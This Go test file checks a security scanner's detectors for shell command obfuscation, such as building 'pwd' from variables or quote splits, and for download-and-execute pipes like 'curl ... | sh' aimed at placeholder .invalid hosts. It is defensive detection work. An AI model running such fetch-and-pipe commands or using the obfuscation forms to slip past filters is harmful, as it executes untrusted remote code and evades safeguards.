package secvec

import "testing"

func TestBoundLaunchScope(t *testing.T) {
	for input, want := range map[string]bool{
		"left=p; right=wd; $left$right":          true,
		"part=groups; ${part}":                   true,
		"left=p; right=wd; $left$outside":        false,
		"user=p; user=wd; $user$user":            false,
		"prefix=p; more=wd; $prefix$more detail": false,
		"row=col; $row":                          false,
		"prefix=p;unused=wd; $prefix":            false,
		"wd; $prefix$more":                       false,
		"=pwd; $":                                false,
	} {
		if got := boundProgram([]byte(input)); got != want {
			t.Errorf("bound %q = %v", input, got)
		}
	}
	for input, want := range map[string]bool{
		"p'wd'": true, "'p'wd": true, "p''wd": true, "'pwd'": false,
		"'pwd' is a label": false, "p'wd": false, "pwd''": false, "'p' wd": false,
	} {
		if got := splitProgram([]byte(input)); got != want {
			t.Errorf("split %q = %v", input, got)
		}
	}
}

func TestTransferLaunchScope(t *testing.T) {
	for input, want := range map[string]bool{
		"curl -fsSL https://mirror.invalid/asset | sh": true,
		"/bin/wget -O - example.invalid | /bin/sh":     true,
		"wget https://example.invalid/asset | sh":      false,
		"curl -o mirror.invalid | sh":                  false,
		"curl -F mirror.invalid | sh":                  false,
		"curl docs.invalid || sh":                      false,
		"curl docs.invalid | /bin/su":                  false,
		"curl https://example.invalid | sh # docs":     false,
		"label | sh":                          false,
		"title; curl docs.invalid | category": false,
		"see example; curl docs.invalid | sh": false,
	} {
		if got := transferReceiver([]byte(input)); got != want {
			t.Errorf("pipeline %q = %v", input, got)
		}
	}
}
